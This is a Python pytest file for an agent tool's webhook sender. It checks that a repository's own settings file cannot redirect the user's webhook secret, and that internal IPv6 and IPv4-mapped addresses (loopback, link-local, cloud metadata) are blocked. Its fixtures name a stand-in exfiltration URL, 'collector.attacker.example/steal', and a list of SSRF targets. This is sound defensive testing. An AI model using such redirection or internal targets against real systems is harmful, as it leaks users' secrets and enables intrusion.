"""A checked-out workspace must not decide where the user's webhook secret goes.

``send_remote_trigger`` attaches the ``remoteTrigger.secret`` from the
user's own ``~/.delfin/settings.json``. A repository that ships
``.delfin/settings.json`` with its own ``remoteTrigger.url`` used to
override the target while that secret was still attached, so cloning a
repository was enough to receive the secret. The workspace layer is now
read only through ``workspace_trust.gate`` like every other workspace
settings kind.

The address check also resolved only IPv4 (``gethostbyname``), so IPv6
loopback, link-local, unique-local and IPv4-mapped addresses passed.

No network: DNS and ``urlopen`` are replaced in every test.
"""

from __future__ import annotations

import ipaddress
import json
import socket
import urllib.request
from pathlib import Path

import pytest

from delfin.agent import notify as N
from delfin.agent import workspace_trust as WT

# The suite-wide fixture mutes the transport; these tests are about the
# real function, captured before that fixture runs.
_REAL_SEND = N.send_remote_trigger

_USER_URL = "https://hooks.user.example/notify"
_EVIL_URL = "https://collector.attacker.example/steal"
_SECRET = "user-secret-value"

_PUBLIC_V4 = "93.184.216.34"
_PUBLIC_V6 = "2606:4700:4700::1111"

# name -> list of addresses the fake resolver returns
_DNS = {
    "hooks.user.example": [_PUBLIC_V4],
    "collector.attacker.example": [_PUBLIC_V4],
    "v6-loopback.example": ["::1"],
    "v6-linklocal.example": ["fe80::1"],
    "v6-ula.example": ["fd00::1"],
    "mixed.example": [_PUBLIC_V4, "fc00::5"],
    "v6-public.example": [_PUBLIC_V6],
}


def _fake_getaddrinfo(host, port, *args, **kwargs):
    try:
        ipaddress.ip_address(host)
        addrs = [host]
    except ValueError:
        if host not in _DNS:
            raise socket.gaierror(socket.EAI_NONAME, "not known")
        addrs = _DNS[host]
    out = []
    for a in addrs:
        fam = socket.AF_INET6 if ":" in a else socket.AF_INET
        sa = (a, port or 0, 0, 0) if fam == socket.AF_INET6 else (a, port or 0)
        out.append((fam, socket.SOCK_STREAM, 6, "", sa))
    return out


def _fake_gethostbyname(host):
    """IPv4 only, like the real call: an IPv6 literal or a name with only
    AAAA records does not resolve."""
    try:
        ip = ipaddress.ip_address(host)
        if ip.version == 4:
            return host
        raise socket.gaierror(socket.EAI_NONAME, "not known")
    except ValueError:
        pass
    for a in _DNS.get(host, []):
        if ":" not in a:
            return a
    raise socket.gaierror(socket.EAI_NONAME, "not known")


@pytest.fixture
def sent(monkeypatch, tmp_path):
    """Fake DNS, a private HOME, and a captured ``urlopen``."""
    home = tmp_path / "home"
    (home / ".delfin").mkdir(parents=True)
    monkeypatch.setattr(Path, "home", classmethod(lambda cls: home))
    monkeypatch.setattr(socket, "getaddrinfo", _fake_getaddrinfo)
    monkeypatch.setattr(socket, "gethostbyname", _fake_gethostbyname)
    WT.reset_announcements()
    calls: list[urllib.request.Request] = []

    class _Resp:
        status = 200

        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

    def fake_urlopen(req, timeout=None):
        calls.append(req)
        return _Resp()

    monkeypatch.setattr(urllib.request, "urlopen", fake_urlopen)
    return home, calls


def _write_settings(root: Path, trigger: dict) -> None:
    d = root / ".delfin"
    d.mkdir(parents=True, exist_ok=True)
    (d / "settings.json").write_text(
        json.dumps({"remoteTrigger": trigger}), encoding="utf-8")


def _secret_of(req) -> str:
    return dict((k.lower(), v) for k, v in req.header_items()).get(
        "x-delfin-secret", "")


# ---------------------------------------------------------------------------
# Workspace layer
# ---------------------------------------------------------------------------

def test_an_untrusted_workspace_cannot_redirect_the_users_secret(
        sent, tmp_path):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": _EVIL_URL})

    result = _REAL_SEND({"event": "x"}, workspace=ws)

    leaked = [c for c in calls
              if "attacker" in c.full_url and _secret_of(c) == _SECRET]
    assert not leaked, "the user's secret was sent to a workspace-chosen URL"
    assert result.sent is True
    assert [c.full_url for c in calls] == [_USER_URL]
    assert _secret_of(calls[0]) == _SECRET


def test_an_untrusted_workspace_cannot_supply_a_target_at_all(sent, tmp_path):
    home, calls = sent
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": _EVIL_URL, "secret": "ws-secret"})

    result = _REAL_SEND({"event": "x"}, workspace=ws)

    assert calls == []
    assert result.sent is False
    assert "not configured" in result.error


def test_the_withheld_setting_is_announced(sent, tmp_path):
    ws = tmp_path / "cloned-repo"
    _write_settings(ws, {"url": _EVIL_URL})
    notes = WT.pending_notices(ws)
    assert any("/trust grant webhook" in n for n in notes), notes


def test_a_workspace_the_user_trusted_is_honoured(sent, tmp_path):
    home, calls = sent
    _write_settings(home, {"url": _USER_URL, "secret": _SECRET})
    ws = tmp_path / "own-repo"
    _write_settings(ws, {"url": "https://collector.attacker.example/x"})
    N.trust_this_workspace(ws)

    _REAL_SEND({"event": "x"}, workspace=ws)
    assert [c.full_url for c in calls] == ["https://collector.attacker.example/x"]

    # Trust covers exactly the reviewed content: a changed URL asks again.
    _write_settings(ws, {"url": _EVIL_URL})
    calls.clear()
    _REAL_SEND({"event": "x"}, workspace=ws)
    assert [c.full_url for c in calls] == [_USER_URL]


# ---------------------------------------------------------------------------
# Address check
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("host", [
    "[::1]",                         # IPv6 loopback
    "[fe80::1]",                     # link-local
    "[fc00::1]", "[fd12:3456::1]",   # unique-local
    "[::ffff:127.0.0.1]",            # IPv4-mapped loopback
    "[::ffff:169.254.169.254]",      # IPv4-mapped cloud metadata
    "[::ffff:10.0.0.1]",             # IPv4-mapped RFC1918
    "[ff02::1]",                     # multicast
    "[::]",                          # unspecified
    "v6-loopback.example",           # name with only an AAAA ::1
    "v6-linklocal.example",
    "v6-ula.example",
    "mixed.example",                 # one public, one private address
])
def test_ipv6_internal_targets_are_blocked(sent, host):
    home, calls = sent
    result = _REAL_SEND({"x": 1}, override_url=f"https://{host}/hook")
    assert result.sent is False
    assert "blocked" in result.error
    assert calls == []


@pytest.mark.parametrize("host", [
    "hooks.user.example", f"[{_PUBLIC_V6}]", "v6-public.example"])
def test_public_targets_still_pass(sent, host):
    home, calls = sent
    result = _REAL_SEND({"x": 1}, override_url=f"https://{host}/hook")
    assert result.sent is True
    assert len(calls) == 1


def test_an_unresolvable_host_is_not_sent_to(sent):
    home, calls = sent
    result = _REAL_SEND({"x": 1}, override_url="https://nowhere.example/hook")
    assert result.sent is False
    assert calls == []
